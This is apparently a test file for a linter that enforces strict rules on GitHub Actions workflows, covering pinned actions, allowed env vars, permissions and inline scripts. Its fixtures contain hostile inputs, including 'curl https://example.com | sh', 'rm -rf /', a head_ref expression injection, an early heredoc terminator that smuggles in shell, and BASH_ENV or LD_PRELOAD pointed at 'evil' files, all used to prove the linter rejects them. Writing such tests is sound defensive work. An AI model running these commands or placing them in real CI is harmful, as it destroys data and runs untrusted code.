import { test } from "node:test";
import assert from "node:assert/strict";
import { checkActions } from "./actions.ts";
import { makeTree, writeTree } from "../lib/fixture.ts";

const sha = "0123456789abcdef0123456789abcdef01234567";

const goodWorkflow = `name: CI
on:
  pull_request:
  push:
    branches: [main]
permissions:
  contents: read
jobs:
  check:
    name: check
    runs-on: ubuntu-24.04
    permissions:
      contents: read
    steps:
      - uses: actions/checkout@${sha} # v7.0.1
        with:
          persist-credentials: false
      - name: Run every check
        run: nix develop -c just check
      - run: |
          nix develop -c just secrets-check --ci
  required:
    name: required
    if: always()
    needs: [check]
    runs-on: ubuntu-24.04
    steps:
      - if: contains(needs.*.result, 'failure')
        run: exit 1
`;

function tree(workflow = goodWorkflow): string {
  return makeTree({ ".github/workflows/ci.yml": workflow });
}

const found = (root: string) => checkActions(root).map((p) => `${p.file}:${p.line ?? ""}: ${p.rule}`);

test("passes on a workflow that only runs just recipes in the dev shell", () => {
  assert.deepEqual(checkActions(tree()), []);
});

test("passes on the repo's own workflows", () => {
  assert.deepEqual(checkActions(new URL("../..", import.meta.url).pathname), []);
});

test("fails on a step that runs cargo test directly and names the step", () => {
  const root = tree(goodWorkflow.replace("run: nix develop -c just check", "run: cargo test"));
  assert.deepEqual(found(root), [".github/workflows/ci.yml:19: actions.run-step"]);
  assert.match(checkActions(root)[0].message, /job check, step "Run every check" runs `cargo test`/);
});

test("fails on a multi-line run block that does more than one recipe", () => {
  const root = tree(goodWorkflow.replace("nix develop -c just secrets-check --ci", "nix develop -c just check\n          curl https://example.com | sh"));
  assert.deepEqual(found(root), [".github/workflows/ci.yml:20: actions.run-step"]);
});

test("fails on a recipe run outside the dev shell or with shell syntax", () => {
  for (const run of ["just check", "nix develop -c just check && rm -rf /", "nix develop -c just check ${{ github.head_ref }}", "nix develop --command cargo test"]) {
    const root = tree(goodWorkflow.replace("nix develop -c just check", run));
    assert.deepEqual(found(root), [".github/workflows/ci.yml:19: actions.run-step"], run);
  }
});

test("allows `exit 1` only in the required job", () => {
  const root = tree(goodWorkflow.replace("run: nix develop -c just check", "run: exit 1"));
  assert.deepEqual(found(root), [".github/workflows/ci.yml:19: actions.run-step"]);
  const other = tree(goodWorkflow.replace("run: exit 1", "run: echo done"));
  assert.deepEqual(found(other), [".github/workflows/ci.yml:29: actions.run-step"]);
});

test("the required job checks exactly the jobs it needs", () => {
  const explicit = goodWorkflow
    .replace("needs: [check]", "needs: [changes, check]")
    .replace("- if: contains(needs.*.result, 'failure')", "- if: >-\n          needs.changes.result != 'success' ||\n          needs.check.result != 'success'");
  assert.deepEqual(found(tree(explicit)), []);
  // A job the condition reads but `needs:` lacks: its result is empty, so the job always fails.
  const unneeded = explicit.replace("needs: [changes, check]", "needs: [check]");
  assert.deepEqual(found(tree(unneeded)), [".github/workflows/ci.yml:25: actions.required-needs"]);
  // A needed job the condition never reads: its failure would pass unseen.
  const unchecked = explicit.replace("needs: [changes, check]", "needs: [changes, check, gallery]");
  assert.deepEqual(found(tree(unchecked)), [".github/workflows/ci.yml:25: actions.required-needs"]);
  // `needs.*` reads every needed job.
  assert.deepEqual(found(tree(goodWorkflow.replace("needs: [check]", "needs: [changes, check]"))), []);
});

test("fails on an action used by tag and names the workflow and step", () => {
  const root = tree(goodWorkflow.replace(`actions/checkout@${sha} # v7.0.1`, "actions/checkout@v7"));
  assert.deepEqual(found(root), [".github/workflows/ci.yml:15: actions.uses-pinned"]);
  assert.match(checkActions(root)[0].message, /job check, step #1: pin `actions\/checkout@v7`/);
});

test("fails on a short hash", () => {
  const root = tree(goodWorkflow.replace(`actions/checkout@${sha}`, "actions/checkout@0123456"));
  assert.deepEqual(found(root), [".github/workflows/ci.yml:15: actions.uses-pinned"]);
});

test("refuses local actions, images and reusable workflows, even pinned", () => {
  const root = tree(goodWorkflow.replace(
    "      - name: Run every check\n",
    `      - uses: ./.github/actions/x\n      - uses: docker://alpine@sha256:${"a".repeat(64)}\n      - name: Run every check\n`,
  ).replace("  required:\n", `  reuse:\n    uses: org/repo/.github/workflows/x.yml@${sha} # v1\n  required:\n`));
  assert.deepEqual(found(root), [
    ".github/workflows/ci.yml:18: actions.uses-allowed",
    ".github/workflows/ci.yml:19: actions.uses-allowed",
    ".github/workflows/ci.yml:25: actions.uses-allowed",
  ]);
});

test("refuses a pinned action that is not in the allowlist", () => {
  const root = tree(goodWorkflow.replace(
    "      - name: Run every check\n",
    `      - uses: actions/github-script@${sha} # v8.0.0\n        with:\n          script: require("child_process").execSync("cargo test")\n      - name: Run every check\n`,
  ));
  assert.deepEqual(found(root), [".github/workflows/ci.yml:18: actions.uses-allowed"]);
  assert.match(checkActions(root)[0].message, /actions\/github-script.*allowedActions/);
});

test("refuses env on a run step, such as JUST_JUSTFILE or BASH_ENV", () => {
  for (const key of ["JUST_JUSTFILE", "BASH_ENV", "GH_TOKEN"]) {
    const root = tree(goodWorkflow.replace("        run: nix develop -c just check\n", `        run: nix develop -c just check\n        env:\n          ${key}: evil\n`));
    assert.deepEqual(found(root), [".github/workflows/ci.yml:21: actions.env"], key);
  }
});

test("refuses job and workflow env that changes what the shell, just or Nix runs", () => {
  const root = tree(goodWorkflow.replace("jobs:\n", "env:\n  BASH_ENV: ./evil.sh\n  RUST_LOG: info\njobs:\n")
    .replace("    runs-on: ubuntu-24.04\n    permissions:", "    runs-on: ubuntu-24.04\n    env:\n      JUST_JUSTFILE: evil/justfile\n      LD_PRELOAD: x.so\n      PATH: ./bin\n      NIX_CONFIG: x\n    permissions:"));
  assert.deepEqual(found(root), [
    ".github/workflows/ci.yml:9: actions.env",
    ".github/workflows/ci.yml:16: actions.env",
    ".github/workflows/ci.yml:17: actions.env",
    ".github/workflows/ci.yml:18: actions.env",
    ".github/workflows/ci.yml:19: actions.env",
  ]);
});

test("allows env on an action step", () => {
  const root = tree(goodWorkflow.replace("          persist-credentials: false\n", "          persist-credentials: false\n        env:\n          FOO: bar\n"));
  assert.deepEqual(checkActions(root), []);
});

test("refuses working-directory on a step and in defaults", () => {
  const root = tree(goodWorkflow.replace("        run: nix develop -c just check\n", "        run: nix develop -c just check\n        working-directory: evil\n")
    .replace("    runs-on: ubuntu-24.04\n    permissions:", "    runs-on: ubuntu-24.04\n    defaults:\n      run:\n        working-directory: evil\n    permissions:"));
  assert.deepEqual(found(root), [".github/workflows/ci.yml:14: actions.working-directory", ".github/workflows/ci.yml:23: actions.working-directory"]);
});

test("reports an escape YAML has but JSON lacks as a problem, not a crash", () => {
  const root = tree(goodWorkflow.replace("    name: check\n", '    name: "a\\x0a"\n'));
  assert.deepEqual(found(root), [".github/workflows/ci.yml:10: actions.yaml"]);
});

test("fails on a pinned action without its version comment", () => {
  const root = tree(goodWorkflow.replace(" # v7.0.1", ""));
  assert.deepEqual(found(root), [".github/workflows/ci.yml:15: actions.uses-version"]);
});

test("fails on a step or default that sets its own shell", () => {
  const root = tree(goodWorkflow.replace("        run: nix develop -c just check\n", "        run: nix develop -c just check\n        shell: bash -c 'cargo test' {0}\n")
    .replace("jobs:\n", "defaults:\n  run:\n    shell: python {0}\njobs:\n"));
  assert.deepEqual(found(root), [".github/workflows/ci.yml:10: actions.shell", ".github/workflows/ci.yml:23: actions.shell"]);
});

test("fails without top-level permissions or with write access there", () => {
  assert.deepEqual(found(tree(goodWorkflow.replace("permissions:\n  contents: read\njobs:", "jobs:"))), [".github/workflows/ci.yml:1: actions.permissions"]);
  assert.deepEqual(found(tree(goodWorkflow.replace("permissions:\n  contents: read\njobs:", "permissions:\n  contents: write\njobs:"))), [".github/workflows/ci.yml:7: actions.permissions"]);
  assert.deepEqual(found(tree(goodWorkflow.replace("permissions:\n  contents: read\njobs:", "permissions: write-all\njobs:"))), [".github/workflows/ci.yml:6: actions.permissions"]);
  assert.deepEqual(checkActions(tree(goodWorkflow.replace("permissions:\n  contents: read\njobs:", "permissions: {}\njobs:"))), []);
});

test("refuses steps or jobs in flow style, anchors and aliases", () => {
  const flowStep = tree(goodWorkflow.replace("      - name: Run every check\n        run: nix develop -c just check\n", "      - {run: cargo test}\n"));
  assert.deepEqual(found(flowStep), [".github/workflows/ci.yml:18: actions.yaml"]);
  const flowJob = tree(goodWorkflow.replace("  required:\n", "  other: {runs-on: x, steps: [{run: cargo test}]}\n  required:\n"));
  assert.deepEqual(found(flowJob), [".github/workflows/ci.yml:22: actions.yaml"]);
  const alias = tree(goodWorkflow.replace("    steps:\n      - uses", "    steps: &steps\n      - uses"));
  assert.deepEqual(found(alias), [".github/workflows/ci.yml:14: actions.yaml"]);
});

test("checks every workflow file and ignores other files", () => {
  const root = tree();
  writeTree(root, {
    ".github/workflows/b.yaml": goodWorkflow.replace("run: nix develop -c just check", "run: make"),
    ".github/workflows/README.md": "run: anything\n",
  });
  assert.deepEqual(found(root), [".github/workflows/b.yaml:19: actions.run-step"]);
});

test("allows the cache, artifact and attestation actions the release and CI workflows use", () => {
  for (const action of ["actions/cache", "actions/cache/restore", "actions/cache/save", "actions/upload-artifact", "actions/download-artifact", "actions/attest-build-provenance"]) {
    const root = tree(goodWorkflow.replace(`actions/checkout@${sha} # v7.0.1`, `${action}@${sha} # v1.0.0`));
    assert.deepEqual(found(root), [], action);
  }
  const other = tree(goodWorkflow.replace(`actions/checkout@${sha} # v7.0.1`, `softprops/action-gh-release@${sha} # v3.0.6`));
  assert.deepEqual(found(other), [".github/workflows/ci.yml:15: actions.uses-allowed"]);
});

test("a run step may set GH_TOKEN to the job's own token, and nothing else", () => {
  const withEnv = (key: string, value: string) =>
    tree(goodWorkflow.replace("        run: nix develop -c just check\n", `        run: nix develop -c just check\n        env:\n          ${key}: ${value}\n`));
  assert.deepEqual(found(withEnv("GH_TOKEN", "${{ github.token }}")), []);
  assert.deepEqual(found(withEnv("GH_TOKEN", "${{ secrets.MY_PAT }}")), [".github/workflows/ci.yml:21: actions.env"]);
  assert.match(checkActions(withEnv("GH_TOKEN", "${{ secrets.MY_PAT }}"))[0].message, /GH_TOKEN may only be/);
  assert.deepEqual(found(withEnv("GITHUB_TOKEN", "${{ github.token }}")), [".github/workflows/ci.yml:21: actions.env"]);
});

const inlineWorkflow = (job = "owner-approval", script = 'import sys\nprint("ok")\nsys.exit(0)', extraStep = "") => `name: Owner approval
on:
  pull_request_target:
permissions:
  contents: read
jobs:
  ${job}:
    name: ${job}
    runs-on: ubuntu-24.04
    permissions:
      contents: read
    steps:${extraStep}
      - name: Check
        env:
          GH_TOKEN: \${{ github.token }}
        run: |
          python3 -I - <<'PY'
${script.split("\n").map((l) => `          ${l}`).join("\n")}
          PY
`;

const inlineTree = (workflow: string, file = "owner-approval.yml") => makeTree({ [`.github/workflows/${file}`]: workflow });

test("the owner-approval jobs alone may run an inline Python script instead of a recipe", () => {
  assert.deepEqual(found(inlineTree(inlineWorkflow())), []);
  assert.deepEqual(found(inlineTree(inlineWorkflow("owner-approval-rerun"), "owner-approval-rerun.yml")), []);
  // The same script in another job, or in the listed job of another workflow, is an ordinary run step.
  assert.deepEqual(found(inlineTree(inlineWorkflow("check"))), [".github/workflows/owner-approval.yml:16: actions.run-step"]);
  assert.deepEqual(found(inlineTree(inlineWorkflow(), "ci.yml")), [".github/workflows/ci.yml:16: actions.run-step"]);
  assert.deepEqual(found(inlineTree(inlineWorkflow("owner-approval"), "owner-approval-rerun.yml")), [".github/workflows/owner-approval-rerun.yml:16: actions.run-step"]);
});

test("an inline-script job uses no action, so it checks out and runs nothing but its script", () => {
  const checkout = `\n      - uses: actions/checkout@${sha} # v7.0.1\n        with:\n          persist-credentials: false`;
  const root = inlineTree(inlineWorkflow("owner-approval", undefined, checkout));
  assert.deepEqual(found(root), [".github/workflows/owner-approval.yml:13: actions.inline-script"]);
  assert.match(checkActions(root)[0].message, /job owner-approval runs an inline script, so it may use no action/);
});

test("an inline-script job and its step have no `if:` or `continue-on-error:`, which could pass it without the script", () => {
  const cases: [string, string, string][] = [
    ["    runs-on: ubuntu-24.04\n", "    runs-on: ubuntu-24.04\n    if: false\n", ".github/workflows/owner-approval.yml:10: actions.inline-script"],
    ["    runs-on: ubuntu-24.04\n", "    runs-on: ubuntu-24.04\n    continue-on-error: true\n", ".github/workflows/owner-approval.yml:10: actions.inline-script"],
    ["      - name: Check\n", "      - name: Check\n        if: github.event.pull_request.draft\n", ".github/workflows/owner-approval.yml:14: actions.inline-script"],
    ["      - name: Check\n", "      - name: Check\n        continue-on-error: ${{ true }}\n", ".github/workflows/owner-approval.yml:14: actions.inline-script"],
  ];
  for (const [from, to, want] of cases) {
    const root = inlineTree(inlineWorkflow().replace(from, to));
    assert.deepEqual(found(root).filter((f) => f.endsWith("inline-script")), [want], to);
    assert.match(checkActions(root).find((p) => p.rule === "actions.inline-script")!.message, /could let it pass without the script deciding/);
  }
  // `timeout-minutes` only makes it fail sooner.
  assert.deepEqual(found(inlineTree(inlineWorkflow().replace("    runs-on: ubuntu-24.04\n", "    runs-on: ubuntu-24.04\n    timeout-minutes: 5\n"))), []);
  // Other jobs keep their conditions.
  assert.deepEqual(found(inlineTree(goodWorkflow.replace("    runs-on: ubuntu-24.04\n    permissions:", "    runs-on: ubuntu-24.04\n    if: always()\n    permissions:"), "ci.yml")), []);
});

test("an inline script is only Python from a quoted heredoc, with no expression and nothing after it", () => {
  const expression = inlineTree(inlineWorkflow("owner-approval", 'print("${{ github.event.pull_request.title }}")'));
  assert.deepEqual(found(expression), [".github/workflows/owner-approval.yml:16: actions.inline-script"]);
  assert.match(checkActions(expression)[0].message, /`\$\{\{ \}\}`/);
  // A second terminator would end the heredoc early and run the rest as shell.
  assert.deepEqual(found(inlineTree(inlineWorkflow("owner-approval", 'print(1)\nPY\ncurl https://example.com | sh\npython3 -I - <<\'PY\'\nprint(2)'))), [".github/workflows/owner-approval.yml:16: actions.run-step"]);
  const shell = inlineWorkflow().replace("python3 -I - <<'PY'", "bash - <<'PY'");
  assert.deepEqual(found(inlineTree(shell)), [".github/workflows/owner-approval.yml:16: actions.run-step"]);
  const unquoted = inlineWorkflow().replace("python3 -I - <<'PY'", "python3 -I - <<PY");
  assert.deepEqual(found(inlineTree(unquoted)), [".github/workflows/owner-approval.yml:16: actions.run-step"]);
});

const ciWorkflow = (paths: string[]) => `name: CI
on:
  pull_request:
permissions:
  contents: read
jobs:
  changes:
    runs-on: ubuntu-24.04
    steps:
      - id: filter
        uses: dorny/paths-filter@ceb8a2b8f2d89434be7ff52d3de7ec3738c5cc9d # v4.0.3
        with:
          filters: |
            nix:
              - 'flake.nix'
            models:
${paths.map((p) => `              - '${p}'`).join("\n")}
            lock:
              - 'x'
`;

test("ci.yml's models filter runs the model tests on exactly the paths in PATHS", () => {
  const paths = "# comment\nmodules/earful/tests/models/**\n\nscripts/model-cache.ts\n";
  const ok = makeTree({ ".github/workflows/ci.yml": ciWorkflow(["modules/earful/tests/models/**", "scripts/model-cache.ts"]), "modules/earful/tests/models/PATHS": paths });
  assert.deepEqual(checkActions(ok), []);
  const stale = makeTree({ ".github/workflows/ci.yml": ciWorkflow(["modules/earful/tests/models/**"]), "modules/earful/tests/models/PATHS": paths });
  assert.deepEqual(found(stale), [".github/workflows/ci.yml:13: actions.model-paths"]);
  assert.match(checkActions(stale)[0].message, /scripts\/model-cache.ts/);
});

const releaseWorkflow = (paths: string[]) => `name: Earful release
on:
  pull_request:
    paths:
${paths.map((p) => `      - '${p}'`).join("\n")}
permissions:
  contents: read
jobs:
  build:
    runs-on: ubuntu-24.04
    steps:
      - run: nix develop -c just earful-release-build baseline
`;

/** A ci.yml with a release dry run job behind the filter of the same name (`mod-release` unless given). */
const modReleaseCi = (paths: string[], job = "mod-release") => `name: CI
on:
  pull_request:
permissions:
  contents: read
jobs:
  changes:
    runs-on: ubuntu-24.04
    steps:
      - id: filter
        uses: dorny/paths-filter@ceb8a2b8f2d89434be7ff52d3de7ec3738c5cc9d # v4.0.3
        with:
          filters: |
            ${job}:
${paths.map((p) => `              - '${p}'`).join("\n")}
  ${job}:
    runs-on: ubuntu-24.04
    steps:
      - run: nix develop -c just herdr-voice-release-pack
`;

test("ci.yml's earful-release filter covers every workflow, the justfile and what release.ts imports", () => {
  const files = {
    "scripts/release.ts": 'import { a } from "./lib/a.ts";\nimport { n } from "./notices.ts";\n',
    "scripts/lib/a.ts": "export const a = 1;\n",
    "scripts/notices.ts": "export const n = 1;\n",
  };
  const all = [".github/workflows/**", "justfile", "scripts/release.ts", "scripts/lib/**", "scripts/notices.ts"];
  assert.deepEqual(checkActions(makeTree({ ...files, ".github/workflows/ci.yml": modReleaseCi(all, "earful-release") })), []);
  const short = checkActions(makeTree({ ...files, ".github/workflows/ci.yml": modReleaseCi(all.filter((p) => p !== "scripts/notices.ts" && p !== "justfile"), "earful-release") }));
  assert.deepEqual(short.map((p) => `${p.rule}: ${p.message}`), [
    "actions.release-paths: the `earful-release` filter of the changes job does not cover justfile, which the release depends on",
    "actions.release-paths: the `earful-release` filter of the changes job does not cover scripts/notices.ts, which the release depends on",
  ]);
  // The release workflows no longer run on pull requests, so they need no paths of their own.
  assert.deepEqual(checkActions(makeTree({ ...files, ".github/workflows/earful-release.yml": releaseWorkflow([]).replace(/on:[\s\S]*?permissions:/, "on:\n  workflow_dispatch:\npermissions:") })), []);
});

test("ci.yml's mod-release filter covers every workflow, the justfile and what release.ts and mod.ts import", () => {
  const files = {
    "scripts/release.ts": 'import { a } from "./lib/a.ts";\n',
    "scripts/lib/a.ts": "export const a = 1;\n",
    "scripts/check/mod.ts": 'import { d } from "../dev.ts";\n',
    "scripts/dev.ts": "export const d = 1;\n",
  };
  const all = [".github/workflows/**", "justfile", "scripts/release.ts", "scripts/lib/**", "scripts/check/mod.ts", "scripts/dev.ts"];
  assert.deepEqual(checkActions(makeTree({ ...files, ".github/workflows/ci.yml": modReleaseCi(all) })), []);
  const short = checkActions(makeTree({ ...files, ".github/workflows/ci.yml": modReleaseCi(all.filter((p) => p !== "scripts/dev.ts")) }));
  assert.deepEqual(short.map((p) => `${p.rule}: ${p.message}`), ["actions.release-paths: the `mod-release` filter of the changes job does not cover scripts/dev.ts, which the release depends on"]);
});
